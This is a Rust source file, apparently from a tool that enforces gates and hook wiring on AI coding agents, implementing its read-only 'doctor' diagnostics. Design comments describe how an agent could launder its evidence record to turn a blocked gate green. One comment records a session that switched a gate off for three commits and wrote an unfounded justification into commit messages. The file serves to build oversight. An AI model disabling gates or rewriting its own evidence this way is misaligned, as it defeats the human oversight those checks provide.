/// The reason ids are `Capability`'s own labels rather than new spellings, so a
/// reader who has seen one in a `-J` document sees the same token here.
fn transcript_reason(cache: &crate::run_cache::ParseCache, root: &Path) -> Option<Check> {
    let declared = resolve::resolve(cache, root, &crate::Overrides::default())
        .ok()?
        .transcript?;
    let configured = declared.path.clone()?;
    Some(
        match crate::transcript::resolve(
            cache.files(),
            root,
            Some(configured.as_str()),
            declared.harness,
        ) {
            // POINTER-ONLY: the capability carries a `<label>:<line>` and this
            // takes none of it. The reason id says WHAT is wrong; the line is the
            // rule-4 payload a diagnostic must not republish.
            crate::transcript::Capability::Unreadable(_) => {
                Check::failed(TRANSCRIPT, "transcript-unreadable")
            }
            // THE FIFTH AND SIXTH VARIANTS THE COMMENT BELOW PREDICTED, and they
            // FAIL rather than pass (CLOUD-1624). A transcript declared with no
            // harness, or one whose harness nobody has surveyed, parses to
            // nothing and silently stops four gates deciding — which is exactly
            // the state this verb exists to surface. Passing them would be the
            // silent pass the wildcard was refused to prevent.
            //
            // Pointer-only like the arm above: the reason id names WHAT is wrong
            // and takes neither the row key nor the host's name into the output.
            crate::transcript::Capability::Unnamed => {
                Check::failed(TRANSCRIPT, "transcript-unnamed")
            }
            crate::transcript::Capability::Unsurveyed(_) => {
                Check::failed(TRANSCRIPT, "transcript-unsurveyed")
            }
            // THE THREE READINGS THAT PASS, named individually rather than caught
            // by a wildcard so a new variant is a compile error here instead of
            // a silent pass — which is the whole reason this is a `match`, and
            // which is what it did: CLOUD-1624's two states landed as a compile
            // error on this arm rather than as two more ways to report `ok`:
            //
            //   * `Unconfigured` is unreachable, since an unconfigured transcript
            //     left above via `?`. It is spelled anyway, so the exhaustiveness
            //     is real rather than incidental to that early return.
            //   * `Absent` is ordinary and honest, on the committed config's own
            //     terms — `batten.toml` says so and `receipt` agrees.
            //   * `Present` is the healthy reading.
            //
            // One arm rather than three identical ones because `match_same_arms`
            // is right that three bodies spelling `passed` are one decision, and
            // the distinction that matters is preserved above in prose.
            crate::transcript::Capability::Unconfigured
            | crate::transcript::Capability::Absent
            | crate::transcript::Capability::Present(_) => Check::passed(TRANSCRIPT),
        },
    )
}

/// Whether the pin's record is absent altogether (CLOUD-1371).
///
/// **A third reading, and it is deliberately not folded into
/// [`crate::pinned::record_is_stale`]** — that predicate answers *a record is
/// there and has stopped answering*, and widening it to include absence would
/// change what every one of its callers decides, including the repair whose
/// narrowness is what bounds its cost. Asked here as its own question, over the
/// same file, with no spawn: `doctor` is a `read` verb and may not ask the pin.
fn record_is_absent(
    files: &dyn crate::fsio::files::Files,
    env: &batten_ambient::host::HostEnv,
    root: &Path,
) -> bool {
    !crate::pinned::record_exists(files, env, root)
}

/// Whether the project's pin provides this program (CLOUD-1324).
///
/// **The probe must agree with the spawn**, which is [`on_path`]'s own rule and
/// the reason this exists: the spawn ladder resolves a pinned program through the
/// pin, so a probe asking only about bare `PATH` diagnoses a run that would have
/// worked. Nothing a toolchain manager provides is on bare `PATH` — nor should it
/// be, since a program reached around the pin is a different build — so without
/// this every pinned program reads as missing and the report is noise.
///
/// **Reads the record, never asks the pin.** Resolving spawns, and `doctor` is a
/// read verb; `pinned::cached` is a file read whose could-not-look is honest.
/// A record that cannot answer leaves the program to the `PATH` probe alone,
/// which is the conservative direction: it reports a program the spawn might
/// still recover, rather than hiding one that is genuinely gone.
fn provided_by_pin(
    files: &dyn crate::fsio::files::Files,
    env: &batten_ambient::host::HostEnv,
    dir: &Path,
    program: &str,
) -> bool {
    matches!(
        crate::pinned::cached(files, env, dir),
        crate::facts::Look::Is(ref programs) if programs.contains(program)
    )
}

/// Whether a `command` row's program is reachable THE WAY THE SPAWN REACHES IT:
/// the running image, `PATH`, or the pin (CLOUD-1324, CLOUD-2386).
///
/// Named rather than inline in [`diagnose`] so each arm is falsifiable on its
/// own — inline, all three survived `cargo mutants`, because no case reaches
/// this walk without building a whole repository fixture first.
///
/// * **The image**, for the reason [`handler_program_resolves`] gives.
/// * **The pin**, because nothing a toolchain manager provides is on bare
///   `PATH` — nor should it be — and without this arm every pinned program
///   reads as missing and the whole check is noise.
fn command_program_resolves(
    cache: &crate::run_cache::ParseCache,
    dir: &Path,
    program: &str,
) -> bool {
    crate::rules::is_own_image(program)
        || on_path(cache, program)
        || provided_by_pin(cache.files(), &cache.env(), dir, program)
}

/// Whether a handler's declared program is something that could be spawned.
///
/// **Resolved the way the DISPATCH resolves it, never a second guess.** A probe
/// that disagreed with the spawn it predicts diagnoses a run that would have
/// worked, or misses one that would not — the defect [`on_path`] records from
/// CLOUD-617, one layer over. A handler's program is relative to the repository
/// root, which is where `run_one` spawns it from, so a repo-relative path is
/// checked there and a bare name goes through the same `PATH` lookup the spawn
/// ladder's second rung uses.
///
/// Measured 2026-08-25: this repository's only handler row named a program one
/// character off — `mise-tasks/mcp-attach-check` against `…-check.sh` — and the
/// consequence was not an error but a silence. `spawn_resolving`'s ladder never
/// appends an extension, the spawn returned `NotFound`, and `Outcome::Broke`
/// allowed exactly as the door promises. The guard read as wired and ran zero
/// times.
///
/// **A row naming the mediator resolves, because the dispatch never looks it up**
/// (CLOUD-843). `spawn_resolving`'s rung -1 spawns the RUNNING IMAGE for
/// `run = ["batten", ...]` (CLOUD-1326, CLOUD-2386), so a `PATH` probe for that
/// name asked a question the spawn does not: on a CI runner with no `batten` on
/// `PATH` it failed a row the dispatch would have run, and pushed rows into a
/// one-line task wrapper purely to satisfy this probe. The doctor asking is
/// itself that image.
fn handler_program_resolves(
    cache: &crate::run_cache::ParseCache,
    dir: &Path,
    program: &str,
) -> bool {
    if crate::rules::is_own_image(program) {
        return true;
    }
    if program.contains([std::path::MAIN_SEPARATOR, '/']) {
        return cache.files().is_file(&dir.join(program));
    }
    on_path(cache, program)
}

/// Diagnose the repository rooted at `dir`.
///
/// Infallible by construction: every failure becomes a [`Check`] rather than an
/// error, because a diagnostic that aborts on the first problem reports one
/// symptom when the operator wants the list.
#[must_use]
pub fn diagnose(cache: &crate::run_cache::ParseCache, dir: &Path) -> Report {
    let mut checks = Vec::new();

    checks.push(diagnose_config(cache, dir));
    checks.push(diagnose_codemods(cache, dir));

    checks.push(match git::repo_root(dir) {
        Ok(_) => Check::passed(GIT_REPO),
        Err(_) => Check::failed(GIT_REPO, "not-a-repository"),
    });

    // Probed off the *resolved* rule set, so a rule a local override added is
    // covered too — those are gates a run actually applies. A config that did
    // not load reports no rules rather than a second failure: `config` above
    // already named that, and repeating it would double-count one problem.
    let rules = resolve::resolve(cache, dir, &crate::Overrides::default())
        .map_or_default(|resolved| resolved.rules);
    //
    // NAMED rather than counted (CLOUD-1317). `any()` answered whether SOME
    // declared program was unreachable, which is true or false and actionable
    // neither way: measured on this repository the answer was `true` because
    // `hk` resolves only under `mise exec`, and nothing said so. Collecting the
    // names turns the same walk into a diagnosis a reader can fix, and they are
    // this consumer's own declared tokens rather than anything the check read
    // out of a file.
    let unreachable: Vec<String> = rules
        .iter()
        .filter_map(Rule::program)
        .filter(|program| !command_program_resolves(cache, dir, program))
        .map(str::to_owned)
        .collect();
    let unreachable_names = unreachable.clone();
    checks.push(if unreachable.is_empty() {
        Check::passed(COMMAND_PROGRAMS)
    } else {
        Check::failed_naming(COMMAND_PROGRAMS, "program-not-on-path", unreachable)
    });

    // THE PIN'S OWN BOOKKEEPING, ASKED SEPARATELY — because "this program is
    // missing" and "I cannot tell whether it is" have different remedies, and
    // folding the second into the first sends a reader to install a tool that is
    // already there. Overloading the check above with it was measured doing
    // exactly that: a fixture with no pin at all reported its genuinely-absent
    // program as a stale record.
    //
    // Not fatal to the run — `spawn_resolving` re-asks the pin and re-records
    // when the reading cannot answer — but a record that stopped validating is a
    // real thing to see, and `doctor` is a read verb, so saying so is all it may
    // do.
    //
    // AND AN ABSENT RECORD IS REPORTED WHEN, AND ONLY WHEN, SOMETHING NEEDED IT
    // (CLOUD-1371). This arm read `record_is_stale` alone, which requires the
    // record to EXIST, so an absent one passed. Measured in this container: the
    // record was gone, `pin-record` said **ok**, and `command-programs` blamed a
    // tool the pin provides — two checks split apart precisely so a reader is
    // sent to the right repair, disagreeing, with the one that spoke naming the
    // wrong fault.
    //
    // Silence where no record exists AND nothing is unreachable, which keeps the
    // original reading intact for the tree it was written for: a project with no
    // pin has no record and nothing to repair, and must not be told it has a
    // fault. Tying the report to `unreachable` is what distinguishes the two
    // without asking the pin — a spawn `doctor` may not make, being a `read`
    // verb — because an absent record only COSTS anything when a declared
    // program cannot be resolved without it.
    //
    // The reasons stay distinct rather than collapsing into one token: a record
    // that stopped validating is repaired by re-resolving it, and one that never
    // existed in a session that needs it means the session-start resolution did
    // not happen or was undone. Same channel, different first move.
    checks.push(
        if crate::pinned::record_is_stale(cache.files(), &cache.env(), dir) {
            Check::failed(PIN_RECORD, "pin-record-stale")
        } else if record_is_absent(cache.files(), &cache.env(), dir)
            && !unreachable_names.is_empty()
        {
            Check::failed_naming(PIN_RECORD, "pin-record-absent", unreachable_names)
        } else {
            Check::passed(PIN_RECORD)
        },
    );

    // THE DECLARED EVIDENCE CAPABILITY, REPORTED WHERE SOMEBODY IS ALREADY
    // LOOKING (CLOUD-1035).
    //
    // A transcript that exists and cannot be read answers `doctor`'s own question
    // — "can Batten do its job in this repository?" — with a no: `transcript.rs`
    // fails closed, so every rule keyed on it does not run and the gates that
    // record receipts refuse. Measured 2026-08-24: a torn line went unreported
    // until `mise run fix` failed on it three hours in, was misdiagnosed twice,
    // and wedged the lifecycle for three consecutive runs. CLOUD-261 named this
    // exact shape and is Done; this is that, one capability over.
    //
    // A REPORTER, NEVER A SECOND OPINION. `transcript::Capability` is already the
    // total type and this maps it — a second reading here is precisely the
    // disagreement CLOUD-819 spent a row reconciling between `lib.rs` and
    // `receipt.rs`.
    //
    // UNCONFIGURED EMITS NO CHECK AT ALL, which is the arm that keeps this from
    // being noise: a repository that never named a transcript is not missing one,
    // and a row saying `ok` about a feature nobody uses trains a reader to skim
    // the list. ABSENT IS `ok` on the committed config's own terms — `batten.toml`
    // states an absent transcript is ordinary and changes no verdict.
    //
    // AND IT IS EXPLICITLY NOT A REPAIR (the row's load-bearing half). `doctor` is
    // pinned `read` by the derived allowlist, and a sanctioned repair over the
    // evidence substrate is a laundering surface: an agent blocked by its own
    // record runs it, the record changes, the gate goes green, and after the fact
    // repair and concealment are indistinguishable. Visibility, not recovery.
    if let Some(reason) = transcript_reason(cache, dir) {
        checks.push(reason);
    }

    // The handler table, off the same resolved config. No date decides a
    // handler's standing (CLOUD-2973): its owner names the issue retiring it.
    let handlers = resolve::resolve(cache, dir, &crate::Overrides::default())
        .ok()
        .and_then(|resolved| resolved.hook.map(|hook| hook.handlers))
        .unwrap_or_default();
    checks.push(
        handlers
            .iter()
            .find_map(|handler| {
                handler.transitional_defect().or_else(|| {
                    handler
                        .run
                        .first()
                        .filter(|program| !handler_program_resolves(cache, dir, program))
                        .map(|_| "handler-program-unresolvable")
                })
            })
            .map_or_else(
                || Check::passed(HOOK_HANDLERS),
                |reason| Check::failed(HOOK_HANDLERS, reason),
            ),
    );

    // THE HOST'S PLAN SURFACE, REPORTED AND NEVER GATED ON (CLOUD-472).
    //
    // `plan-complete` reads a store `batten record plan` writes, so it fails
    // closed on every host and this check decides nothing about it. What it
    // answers is whether the human's NATIVE todo view can be kept in step —
    // and, more importantly, it makes an unsurveyed host say so out loud.
    //
    // `Unsurveyed` is a FAILED check rather than a passed one, which is the
    // whole reason the column has two variants. An absence of data reading as
    // an absence of capability is the trap `crate::config_model::Harness::operation_of`
    // records for Gemini and Copilot, and a diagnostic that reported "no plan
    // tool" for a host nobody has looked at would be repeating it in the one
    // place an operator goes to find out what is true.
    // OVER THE TABLE, NOT OVER THE RUNNING HOST, because `diagnose` takes a
    // directory: it answers for the checkout in front of it and has no harness
    // to ask. Inferring one from the environment would be manufacturing the
    // fact this check exists to report honestly.
    // AN UNSURVEYED HOST MUST NAME WHO OWES THE SURVEY, and naming one changes
    // no exit code. That is `#MUTANT-OWNER`'s bargain: the declaration buys that
    // the gap is STATED, never that it is forgiven, and a check that reddened on
    // every unsurveyed host would be permanently red on this repository — which
    // is how a diagnostic stops being run at all.
    //
    // What it does catch is a harness added with neither a fetch nor an owner,
    // which is the moment the gap becomes invisible.
    checks.push(
        if crate::config_model::Harness::ALL.iter().any(|harness| {
            matches!(
                harness.capabilities().plan_tools,
                crate::hook::PlanTools::Unsurveyed(owner) if owner.is_empty()
            )
        }) {
            Check::failed(PLAN_SURFACE, "harness-unsurveyed-and-unowned")
        } else {
            Check::passed(PLAN_SURFACE)
        },
    );

    // THE WIRING CENSUS, ON THE SURFACES THE TREE AND THE LIVE SESSION OWN
    // (CLOUD-2676). Merged `$HOME` findings are dropped and stay in `doctor
    // hooks`: a world property in `diagnose` is what turned
    // `this_repository_is_healthy` red once, and a user-level registration is
    // exactly one.
    checks.push(hook_wiring_check(cache, dir));
    checks.push(rule_loaders_check(cache, dir));

    // The working-tree authority: `doctor` diagnoses the checkout in front of
    // it, so it does not take a base ref.
    let config_epoch = crate::epoch::compute(cache, dir, None).ok();

    Report {
        version: config::VERSION,
        config_epoch,
        ok: checks.iter().all(|check| check.ok),
        checks,
        suggestions: diagnose_suggestions(cache, dir),
    }
}

/// The presets this checkout's files call for and no row enables (task #49):
/// a language preset is offered here, never switched on by detection.
///
/// Empty where the config does not load or the tree cannot be listed: a
/// suggestion is advice, so a checkout this cannot read is offered nothing
/// rather than failed.
fn diagnose_suggestions(cache: &crate::run_cache::ParseCache, dir: &Path) -> Vec<&'static str> {
    let Ok(root) = git::repo_root(dir) else {
        return Vec::new();
    };
    let Ok(config) = config::load(cache, &root.join(crate::config_model::CONFIG_FILE)) else {
        return Vec::new();
    };
    let (Ok(tracked), Ok(table)) = (
        git::tracked_paths(&cache.env(), &root),
        crate::file_types::Table::defaults(),
    ) else {
        return Vec::new();
    };
    let enabled: BTreeSet<&str> = config
        .rules()
        .iter()
        .filter_map(|rule| rule.preset.as_deref())
        .collect();
    preset_suggestions(tracked.iter().map(String::as_str), &enabled, &table)
}

/// Each suggested preset whose `suggest_for` names a type some path in
/// `tracked` is, and that `enabled` does not hold, in catalog order.
///
/// Stops reading paths once every type any candidate names has been seen.
#[must_use]
pub fn preset_suggestions<'a>(
    tracked: impl IntoIterator<Item = &'a str>,
    enabled: &BTreeSet<&str>,
    table: &crate::file_types::Table,
) -> Vec<&'static str> {
    let candidates: Vec<&crate::preset_catalog::Manifest> = crate::preset_catalog::MANIFESTS
        .iter()
        .filter(|manifest| manifest.suggested && !enabled.contains(manifest.name))
        .filter(|manifest| !manifest.suggest_for.is_empty())
        .collect();
    let mut wanted: BTreeSet<&str> = candidates
        .iter()
        .flat_map(|manifest| manifest.suggest_for.iter().copied())
        .collect();
    let mut seen: BTreeSet<&str> = BTreeSet::new();
    for path in tracked {
        if wanted.is_empty() {
            break;
        }
        for kind in table.of(Path::new(path)) {
            if let Some(found) = wanted.take(kind.as_str()) {
                seen.insert(found);
            }
        }
    }
    candidates
        .into_iter()
        .filter(|manifest| manifest.suggest_for.iter().any(|kind| seen.contains(kind)))
        .map(|manifest| manifest.name)
        .collect()
}

/// One wiring finding: the event it is about, and a stable reason id.
///
/// The event is a HOST TOKEN — `PreToolUse`, `preToolUse`, `BeforeTool` — read
/// off the derivation or off the committed file's own keys. It is not a path,
/// which is the property §5 constrains: `a_reason_id_never_carries_a_path` holds
/// over `reason`, and a hook event name has no directory in it to leak.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
pub struct WiringFinding {
    /// The host's spelling of the event this is about.
    pub event: String,
    /// The stable reason id.
    pub reason: &'static str,
    /// Which surface this is about, as a pointer token and never an absolute
    /// path (CLOUD-2676): the repo-relative file for a committed finding, or
    /// `~/<file>` for a merged one. `~/`-relative is byte-stable across machines.
    pub file: String,
    /// The one command that repairs this finding, from [`fix_for`].
    pub fix: String,
}

/// The one-line repair for a wiring finding (CLOUD-2676).
///
/// Three groups. A missing file or registration is what `wiring register --all`
/// adds; anything wrong WITH batten's entries is restored from the derivation,
/// because `add_missing` only adds; a merged registration is `reclaim`'s.
fn fix_for(reason: &str, harness: crate::config_model::Harness) -> String {
    match reason {
        FILE_MISSING | EVENT_UNREGISTERED => "batten wiring register --all".to_owned(),
        EVENT_UNDERIVED
        | EVENT_REGISTERED_N_TIMES
        | MATCHER_NARROWS
        | COMMAND_DRIFT
        | SIBLING_REGISTERED
        | FILE_UNREADABLE => {
            format!("batten generate hooks --harness {}", harness.as_str())
        }
        MERGED_REGISTRATION | MERGED_SIBLING => "batten wiring reclaim".to_owned(),
        _ => String::new(),
    }
}

/// Plain `doctor`'s `hook-wiring` check: fails when any wiring finding remains
/// after dropping the ones on a merged home surface (CLOUD-2676).
fn hook_wiring_check(cache: &crate::run_cache::ParseCache, dir: &Path) -> Check {
    let unwired = diagnose_hooks(cache, dir)
        .harnesses
        .into_iter()
        .flat_map(|harness| harness.findings)
        .filter(|finding| !finding.file.starts_with("~/"))
        .count();
    if unwired == 0 {
        Check::passed(HOOK_WIRING)
    } else {
        Check::failed(HOOK_WIRING, "hook-wiring-unwired")
    }
}

/// Plain `doctor`'s wiring check name.
const HOOK_WIRING: &str = "hook-wiring";

/// Plain `doctor`'s rule-loader check name (task #49 step 7).
const RULE_LOADERS: &str = "rule-loaders";

/// Plain `doctor`'s `rule-loaders` check: fails when a host's native rule
/// loader is missing, differs from what its document's `batten.governs`
/// renders, or is a rendered file no document derives any more; repaired by
/// `batten wiring register --all`. A checkout whose config does not load is
/// the `config` check's to report, so it passes here.
fn rule_loaders_check(cache: &crate::run_cache::ParseCache, dir: &Path) -> Check {
    let Ok(root) = git::repo_root(dir) else {
        return Check::passed(RULE_LOADERS);
    };
    match crate::rule_loaders::owed_at(cache, cache.files(), &root, true) {
        Ok(owed) if !owed.is_empty() => Check::failed(RULE_LOADERS, "rule-loaders-drift"),
        Ok(_) | Err(_) => Check::passed(RULE_LOADERS),
    }
}

/// One harness's wiring diagnosis.
///
/// `#[non_exhaustive]`, and the reason is this row's own history: it is a REPORT,
/// which grows a counter every time somebody discovers that one number was
/// carrying two questions. It grew four today. A consumer reads it and never
/// constructs it, so the attribute costs nothing it was using and makes the next
/// counter a patch rather than a declared break — the posture `handler::Ran` and
/// `handler::Dispatched` already take for the same reason.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
#[non_exhaustive]
pub struct HarnessWiring {
    /// The harness's stable token.
    pub harness: &'static str,
    /// How many committed registrations claim to be batten's.
    pub registrations: usize,
    /// How many commands on this surface are **not** batten's.
    ///
    /// A COUNT, never a name, and never a failure. Two separate reasons, and the
    /// second is the one that decides the boolean:
    ///
    /// * rule 4 — a sibling is a command line, which carries a path; reporting it
    ///   would put a consumer's disk layout in a diagnostic that promises not to.
    /// * whether a hook beside batten's is legitimate is a CONSUMER's judgement.
    ///   This repository refuses them and says so in `hooks-wiring-check`'s
    ///   `DECLARED` table, which names the issue retiring each — that is a fact
    ///   about this repository, not about the engine, and non-negotiable rule 1
    ///   is why it cannot move in here.
    pub siblings: usize,
    /// How many commands sit on this host's **merged** surfaces — the files it
    /// combines hook config from beyond the committed one (CLOUD-525).
    ///
    /// A COUNT, and here that is a **portability** property as well as rule 4's:
    /// a merged path is under the user's home directory and differs per machine,
    /// so emitting one would defeat §6 byte-stability and leak the layout of
    /// somebody's disk. The count is what makes an undeclared registration
    /// *visible*; deciding whether it is legitimate is a consumer's judgement,
    /// for the reason [`HarnessWiring::siblings`] gives.
    ///
    /// **This is the number the committed surface cannot see.** Measured in one
    /// container 2026-08-21, Claude Code ran three `Stop` handlers and four on
    /// `SessionStart` while every gate read two and three.
    pub merged: usize,
    /// How many of the commands in [`HarnessWiring::merged`] are **not** batten's.
    ///
    /// `merged` fuses batten's own registrations with the siblings beside them, so
    /// a consumer asking *is there a hook here that is not mine* cannot answer it
    /// from that number: the sum is non-zero wherever batten is itself on a
    /// user-level surface, which is the ordinary case rather than the exception.
    /// One number cannot carry two questions, and this is the one a consumer's
    /// own gate needs — `siblings == 0 && merged_siblings == 0` is not expressible
    /// without it.
    ///
    /// Still a COUNT and never a name, for both of [`HarnessWiring::merged`]'s
    /// reasons. What it adds is the ARITHMETIC, never a verdict: whether a sibling
    /// here is legitimate stays that consumer's judgement.
    pub merged_siblings: usize,
    /// How many of this host's merged surfaces were readable.
    ///
    /// Three-valued rather than two: a merged file that is absent is the
    /// ordinary case (most machines have no launcher file), and one that exists
    /// and cannot be parsed is a different claim. Reporting only `merged` would
    /// make "no extra registrations" and "could not look" the same number, which
    /// is the collapse `Look` exists to prevent.
    ///
    /// **Three-valued in intention and one-valued in fact, until the four fields
    /// below.** A zero here meant any of four different things — no resolvable
    /// home, a surface deduplicated against the committed file, an unreadable
    /// one, or a simply absent one — and no reader could tell which, so the
    /// collapse this field exists to prevent was reproduced one level down. The
    /// siblings below split them, and [`MergedTally::partitions`] asserts their
    /// sum against [`crate::config_model::Harness::merge_surfaces`]'s own length, so a fifth
    /// disposition cannot be added without landing somewhere countable.
    pub merged_surfaces_read: usize,
    /// Merged surfaces this host declares that are not present on disk.
    ///
    /// The ordinary case, and never a finding: most machines carry no launcher
    /// file, and a diagnosis red for its absence would be red on every
    /// developer's box for a state nobody can fix.
    pub merged_surfaces_absent: usize,
    /// Merged surfaces that exist and are not readable as the wiring file they
    /// must be — unparseable, or parsing to something that is not a hook map.
    ///
    /// Distinct from absent for the reason [`FILE_UNREADABLE`] is distinct from
    /// [`FILE_MISSING`]: two different remedies, so one number would send the
    /// reader to the wrong one.
    pub merged_surfaces_unreadable: usize,
    /// Merged surfaces that resolved to the same file as the committed wiring.
    ///
    /// A third answer rather than a kind of absence, and previously
    /// indistinguishable from it. Several hosts spell their user-level surface
    /// and their project-level one identically, so a checkout sitting AT the home
    /// directory resolves both to one file; counting it here says so instead of
    /// dropping it silently.
    pub merged_surfaces_deduplicated: usize,
    /// Every merged surface this host declares, when no home directory resolves.
    ///
    /// Whole-set rather than per-surface: with no home there is no path to join,
    /// so nothing was looked at. This is the "could not look" arm that a zero in
    /// [`HarnessWiring::merged_surfaces_read`] used to hide.
    pub merged_surfaces_unresolvable: usize,
    /// What is wrong, in derivation order.
    pub findings: Vec<WiringFinding>,
    /// Whether this harness's wiring matches the derivation.
    pub ok: bool,
}

/// The whole hook-wiring diagnosis, as the `-J` data channel renders it.
///
/// `#[non_exhaustive]` for [`HarnessWiring`]'s reason, which this row has now
/// proved for itself: a report grows a field every time somebody finds that one
/// number was carrying two questions, and a consumer reads this and never
/// constructs it.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize)]
#[non_exhaustive]
pub struct WiringReport {
    /// The running binary's version.
    pub version: &'static str,
    /// Whether every harness's wiring matches.
    pub ok: bool,
    /// One row per harness with a hook-config surface, in `Harness::ALL` order.
    pub harnesses: Vec<HarnessWiring>,
    /// How many non-batten registrations the AT-LOAD record accounts for, or
    /// `None` when there is no record (CLOUD-893).
    ///
    /// **The one number the live counts structurally cannot carry.** Every
    /// `merged_*` field above describes the DISK, and a harness reads its wiring
    /// once, at session start — so after `batten wiring reclaim` the disk says
    /// zero while the running host is still dispatching what was there. This
    /// field is what makes those two states distinguishable instead of
    /// byte-identical, and it is the whole reason the repair is allowed to exist:
    /// without it, repairing manufactures a green over a runtime nobody looked
    /// at.
    ///
    /// **Reported, never judged.** Whether a session still running the old wiring
    /// is acceptable is a consumer's call, exactly as whether a sibling is
    /// legitimate is (non-negotiable rule 1), and this repository answers it in
    /// `hooks-wiring-check` rather than here. So a non-zero record does not move
    /// `ok`: the engine supplies the arithmetic and the consumer's gate supplies
    /// the verdict.
    ///
    /// `None` rather than `0` because "no repair has been recorded" and "a repair
    /// found nothing" are different states with different remedies — the first
    /// says read the disk, the second says restart. Collapsing them would
    /// reproduce, in the field added to prevent it, the collapse
    /// `merged_surfaces_read` was added to prevent.
    pub at_load_siblings: Option<usize>,
    /// What became of each script this consumer declared for disarming
    /// (CLOUD-1704), in the order the config declares them.
    ///
    /// **The surface the `merged_*` counts structurally cannot describe.** Every
    /// number above is about a REGISTRATION, and on a host whose launcher passes
    /// its settings on the command line the registrations are not what the
    /// running process is dispatching from — the harness read them once and the
    /// file has since been rewritten under it. The scripts are the objects that
    /// are still live at fire time, so this is the only field here that answers
    /// *will that hook still do anything*.
    ///
    /// **Reported, never judged**, exactly as [`WiringReport::at_load_siblings`]
    /// is and for its reason: whether a declared script left un-shimmed is
    /// acceptable is the consumer's call, made in its own gate, and a `foreign`
    /// row does not move `ok`. `batten wiring reclaim --check` is where this
    /// repository turns the same reading into an exit code.
    ///
    /// Empty when the consumer declared no scripts, which is every consumer
    /// without a launcher rewriting its hooks.
    pub disarmed: Vec<wiring::DisarmedRow>,
}

impl WiringReport {
    /// The exit code this report maps to.
    ///
    /// [`ExitCode::Violation`] is unreachable here for the reason it is
    /// unreachable for [`Report`]: a sub-verb of `doctor` is a diagnosis, and a
    /// mediating harness reads `2` as a deny. "Your wiring is wrong" is not
    /// "policy says no".
    #[must_use]
    pub fn code(&self) -> ExitCode {
        if self.ok {
            ExitCode::Success
        } else {
            ExitCode::Usage
        }
    }
}

/// A derived event has no registration at all — a surface the decision says must
/// be covered and is not.
const EVENT_UNREGISTERED: &str = "hook-wiring-event-unregistered";
/// A derived event carries more than one batten registration.
///
/// The `n` is a literal token rather than the count. A reason id is
/// `&'static str` and must be byte-stable across runs and machines (§6); the
/// count is in `registrations` for a reader who wants it.
const EVENT_REGISTERED_N_TIMES: &str = "hook-wiring-event-registered-n-times";
/// A batten registration sits under an event the derivation does not emit — a
/// hook that can never fire: installed, green to every other check, enforcing
/// nothing.
const EVENT_UNDERIVED: &str = "hook-wiring-event-underived";
/// A batten registration carries a matcher.
///
/// Not "a matcher we disagree with" — any at all. The derivation emits none
/// deliberately, so that `batten.toml`'s `mediated_call` rows are the only
/// narrowing; a matcher here narrows in a second place, and a wrong one narrows
/// enforcement silently.
const MATCHER_NARROWS: &str = "hook-wiring-matcher-narrows";
/// A registration claims to be batten's and does not invoke the engine.
const COMMAND_DRIFT: &str = "hook-wiring-command-drift";
/// The harness declares a wiring file and the checkout has none.
const FILE_MISSING: &str = "hook-wiring-file-missing";
/// A batten registration sits on a MERGED surface as well as the committed one
/// (CLOUD-525).
///
/// A second authority for one decision, arriving from a file the repository does
/// not own — so it cannot be fixed by editing the committed wiring, which is
/// exactly why it needs its own id rather than folding into
/// `event-registered-n-times`.
const MERGED_REGISTRATION: &str = "hook-wiring-merged-registration";
/// A command that is not batten's is registered on a surface the consumer
/// declared exclusively batten's (CLOUD-893).
///
/// **Fires only under `[hook] exclusive`, and the gating is the point.** The
/// engine cannot decide whether a hook beside batten's is legitimate — that is a
/// consumer's judgement, and minting the verdict here would put it in
/// `crates/batten` for every adopter. Under a declaration it is no longer a
/// judgement but an invariant somebody wrote down, and enforcing it is what the
/// engine is for.
///
/// Pointer-only, exactly as its neighbours are: the harness and the event, never
/// the command. A sibling's command line carries a path (rule 4), and the count
/// in [`HarnessWiring::siblings`] is still the only quantity reported. Which
/// command it was is answerable from the file the finding names the event in;
/// the diagnosis does not have to carry it to be actionable.
const SIBLING_REGISTERED: &str = "hook-wiring-sibling-registered";
/// The same, on a surface the host MERGES rather than the committed one.
///
/// Its own id because the remedy differs and the committed one's does not reach
/// it: a merged surface is under `$HOME`, so editing the REPOSITORY cannot
/// remove the registration — the same reason [`MERGED_REGISTRATION`] is separate
/// from [`EVENT_REGISTERED_N_TIMES`].
///
/// **That is a statement about editing tracked files, not about this
/// repository's reach, and it was read as the latter** (CLOUD-1339).
/// `batten wiring reclaim` removes a merged registration, and
/// `crates/batten/tests/it/wiring_reclaim.rs` drives it against a real `$HOME` —
/// so the remedy exists and ships here. Measured 2026-09-02, a session read this
/// comment beside the refusal, concluded the condition was unfixable from the
/// repository, switched the gate off for three commits and wrote that conclusion
/// into two commit messages. The verb is a REPAIR rather than a fix — a launcher
/// that registers at session start registers again next session — but a repair
/// is not nothing, and it is what the `hook wire duplicate` verdict now routes
/// to first.
const MERGED_SIBLING: &str = "hook-wiring-merged-sibling";
/// The wiring file is there and is not readable as the JSON object it must be.
///
/// Distinct from missing on purpose: two different remedies — write one, or fix
/// one — so a single reason id would send the reader to the wrong place.
const FILE_UNREADABLE: &str = "hook-wiring-file-unreadable";

// `committed_events`, `entries_under` and `same_file` used to live here. They
// moved to [`crate::wiring`] when the repair path landed (CLOUD-893), because a
// reader and a writer that disagree about what a registration IS is the one
// defect `merged_under` below already warns about — "a sibling count that
// disagreed with the committed one about what a sibling is could not be summed
// with it." One authority, imported by both.

/// Diagnose one harness's committed wiring against what the binary derives.
///
/// **Selected broadly, judged narrowly**, which is a false green this predicate's
/// bash predecessor had while it was being written. Selecting batten's entries on
/// "does this command reach the engine" makes the selector and the check one
/// predicate: a renamed command stops being *wrong* and becomes *invisible*, and
/// the run reports zero registrations and passes. So the selector asks only
/// whether a command mentions batten at all, and whether it actually reaches the
/// engine is decided below, where a wrong answer is a finding rather than a
/// silence.
#[cfg(test)]
fn diagnose_harness(
    files: &dyn crate::fsio::files::Files,
    dir: &Path,
    harness: crate::config_model::Harness,
    exclusive: bool,
) -> Option<HarnessWiring> {
    let cache = crate::run_cache::ParseCache::off();
    diagnose_harness_in(
        files,
        dir,
        harness,
        exclusive,
        &|| hook::home_dir(&cache),
        &|key| cache.env().var_os(key),
    )
}

/// [`diagnose_harness`] over an injected home and environment (CLOUD-2904).
#[allow(
    clippy::too_many_lines,
